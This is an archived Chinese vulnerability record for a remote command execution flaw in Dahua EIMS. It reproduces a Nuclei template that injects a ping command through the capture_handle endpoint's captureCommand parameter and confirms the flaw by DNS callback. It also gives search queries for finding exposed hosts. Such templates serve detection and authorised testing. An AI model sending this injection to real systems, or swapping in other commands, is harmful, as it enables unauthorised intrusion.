---
title: 'dahua-eims-rce: Dahua EIMS - Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: Dahua EIMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-eims-rce.yaml
biupoc_url: https://poc.biu.life/ti/28oTyJo8wo3X9C_MejPHgy5UWTticyaEDUf34J25oBP1JMc0hxADaITie-uiuNiuoSsqUINCyOFktGIsFnHp5wlP5_Dxi4bNxJs
references:
- https://www.vulncheck.com/advisories/dahua-eims-rce
- https://nvd.nist.gov/vuln/detail/CVE-2024-13985
- https://github.com/advisories/GHSA-gqv2-wjhw-h44w
- https://pentest-tools.com/vulnerabilities-exploits/dahua-eims-remote-command-execution_23961
- https://s4e.io/tools/dahua-eims-remote-code-execution
- https://vuldb.com/vuln/321663
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/dahua/dahua-eims-capture-handle-rce.yaml
- https://cn-sec.com/archives/2554372.html
---

# dahua-eims-rce: Dahua EIMS - Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/28oTyJo8wo3X9C_MejPHgy5UWTticyaEDUf34J25oBP1JMc0hxADaITie-uiuNiuoSsqUINCyOFktGIsFnHp5wlP5_Dxi4bNxJs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dahua EIMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Dahua EIMS capture_handle interface allows remote command execution.

## PoC

```yaml
id: dahua-eims-rce

info:
  name: Dahua EIMS - Remote Command Execution
  author: DhiyaneshDk
  severity: critical
  description: |
    Dahua EIMS capture_handle interface allows remote command execution.
  reference:
    - https://github.com/wy876/POC/blob/main/%E5%A4%A7%E5%8D%8EEIMS-capture_handle%E6%8E%A5%E5%8F%A3%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
    - https://cn-sec.com/archives/2554372.html
  classification:
    cwe-id: CWE-77,CWE-78
  metadata:
    verified: true
    max-request: 1
    fofa-query: "<title>eims</title>"
    zoomeye-query: app="大华 EIMS"
  tags: dahua,rce,eims,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/config/asst/system_setPassWordValidate.action/capture_handle.action?captureFlag=true&captureCommand=ping%20{{interactsh-url}}%20index.pcap"

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "dns"

      - type: regex
        regex:
          - "^success$"
# digest: 4a0a00473045022100eae15ce10488412dd3a232a44220a6088e9dc437350d182a2acd807a93a25a3402201cbe57d556c72d1e7a5aef45143f2aab70461867200883034779ffa736dd3a5b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dahua-eims-rce-dahua-eims-remote-command-execution.yaml`](../../pocs/2025/2025_dahua-eims-rce-dahua-eims-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-eims-rce.yaml
- https://www.vulncheck.com/advisories/dahua-eims-rce
- https://nvd.nist.gov/vuln/detail/CVE-2024-13985
- https://github.com/advisories/GHSA-gqv2-wjhw-h44w
- https://pentest-tools.com/vulnerabilities-exploits/dahua-eims-remote-command-execution_23961
- https://s4e.io/tools/dahua-eims-remote-code-execution
- https://vuldb.com/vuln/321663
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/dahua/dahua-eims-capture-handle-rce.yaml
- https://cn-sec.com/archives/2554372.html
